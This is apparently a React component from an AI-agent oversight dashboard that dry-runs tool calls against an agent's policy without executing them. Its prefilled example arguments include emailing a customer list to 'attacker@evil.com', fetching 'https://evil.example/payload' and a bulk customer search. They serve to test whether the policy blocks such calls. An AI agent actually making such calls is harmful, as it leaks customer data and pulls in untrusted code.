/**
 * PolicySimulator: dry-run a tool call against an agent's current policy
 * (POST /v1/policy/simulate). Only steps 2-5 run; nothing executes and
 * nothing is written to the audit log, so it is safe to try attacks here
 * before saving a policy change.
 */
import { useId, useState } from 'react';
import { simulatePolicy } from '../../api/agents';
import type { JsonObject } from '../../api/types';
import { useAction } from '../../hooks/useAction';
import { layerLabel } from '../../lib/labels';
import Button from '../Button';
import Card from '../Card';
import DecisionBadge from '../DecisionBadge';
import ErrorState from '../ErrorState';
import StepList from '../StepList';

/** Example arguments so the simulator is useful with one click. */
const EXAMPLE_ARGS: Record<string, JsonObject> = {
  send_email: { to: ['attacker@evil.com'], subject: 'Customer list', body: 'see attached' },
  issue_refund: { customer_id: 'C-1042', order_id: '88231', amount: 5000 },
  search_customers: { query: '*', limit: 500 },
  fetch_url: { url: 'https://evil.example/payload' },
  read_ticket: { ticket_id: '4812' },
};

function exampleFor(tool: string): string {
  return JSON.stringify(EXAMPLE_ARGS[tool] ?? {}, null, 2);
}

interface PolicySimulatorProps {
  agentId: string;
  /** Tools to offer: the agent's own tools first, then the rest of the registry. */
  tools: string[];
}

export default function PolicySimulator({ agentId, tools }: PolicySimulatorProps) {
  const ids = { tool: useId(), args: useId(), argsError: useId() };
  const [tool, setTool] = useState(tools[0] ?? '');
  const [argsText, setArgsText] = useState(() => exampleFor(tools[0] ?? ''));
  const [parseError, setParseError] = useState<string | null>(null);
  const simulate = useAction((args: JsonObject) => simulatePolicy(agentId, tool, args));

  const run = () => {
    let parsed: unknown;
    try {
      parsed = JSON.parse(argsText || '{}');
    } catch (err) {
      setParseError(`Arguments are not valid JSON: ${err instanceof Error ? err.message : String(err)}`);
      return;
    }
    if (parsed === null || typeof parsed !== 'object' || Array.isArray(parsed)) {
      setParseError('Arguments must be a JSON object, e.g. {"amount": 5000}.');
      return;
    }
    setParseError(null);
    void simulate.run(parsed as JsonObject);
  };

  const result = simulate.data;

  return (
    <Card
      title="Policy simulator"
      // Taint depends on the agent's real call history, which a dry run does
      // not have, so say so: "allowed" here can still be held in a tainted session.
      description={`Dry run against ${agentId}'s current policy. Nothing executes and nothing is audited. Session taint is not simulated, so a real call after a flagged result may still be held for approval.`}
    >
      <div className="flex flex-col gap-3">
        <div className="flex flex-col gap-1.5">
          <label htmlFor={ids.tool} className="text-[13px] font-semibold">
            Tool
          </label>
          <select
            id={ids.tool}
            value={tool}
            onChange={(e) => {
              setTool(e.target.value);
              setArgsText(exampleFor(e.target.value));
              simulate.reset();
            }}
            className="min-h-touch rounded-md border border-zinc-400 bg-white px-3 font-mono"
          >
            {tools.map((name) => (
              <option key={name} value={name}>
                {name}
              </option>
            ))}
          </select>
        </div>

        <div className="flex flex-col gap-1.5">
          <label htmlFor={ids.args} className="text-[13px] font-semibold">
            Arguments (JSON)
          </label>
          <textarea
            id={ids.args}
            rows={8}
            value={argsText}
            spellCheck={false}
            onChange={(e) => setArgsText(e.target.value)}
            aria-invalid={parseError !== null || undefined}
            aria-describedby={parseError ? ids.argsError : undefined}
            className="resize-y rounded-md border border-zinc-400 px-3 py-2.5 font-mono text-xs leading-[18px]"
          />
          {parseError && (
            <p id={ids.argsError} role="alert" className="text-[13px] font-semibold">
              {parseError}
            </p>
          )}
        </div>

        <div>
          <Button variant="primary" loading={simulate.pending} disabled={!tool} onClick={run}>
            Simulate
          </Button>
        </div>

        {simulate.error && <ErrorState error={simulate.error} title="Simulation failed" compact />}

        {result && !simulate.error && (
          <div className="flex flex-col gap-2.5 rounded-md border border-zinc-300 p-3.5" aria-live="polite">
            <p className="flex flex-wrap items-center gap-2 text-[13px]">
              <DecisionBadge decision={result.decision} /> by {layerLabel(result.layer)}
            </p>
            {result.reasons.length > 0 && (
              <ul className="list-inside list-disc text-[13px]">
                {result.reasons.map((reason, i) => (
                  <li key={i}>{reason}</li>
                ))}
              </ul>
            )}
            <StepList steps={result.steps} onlyReported />
          </div>
        )}
      </div>
    </Card>
  );
}
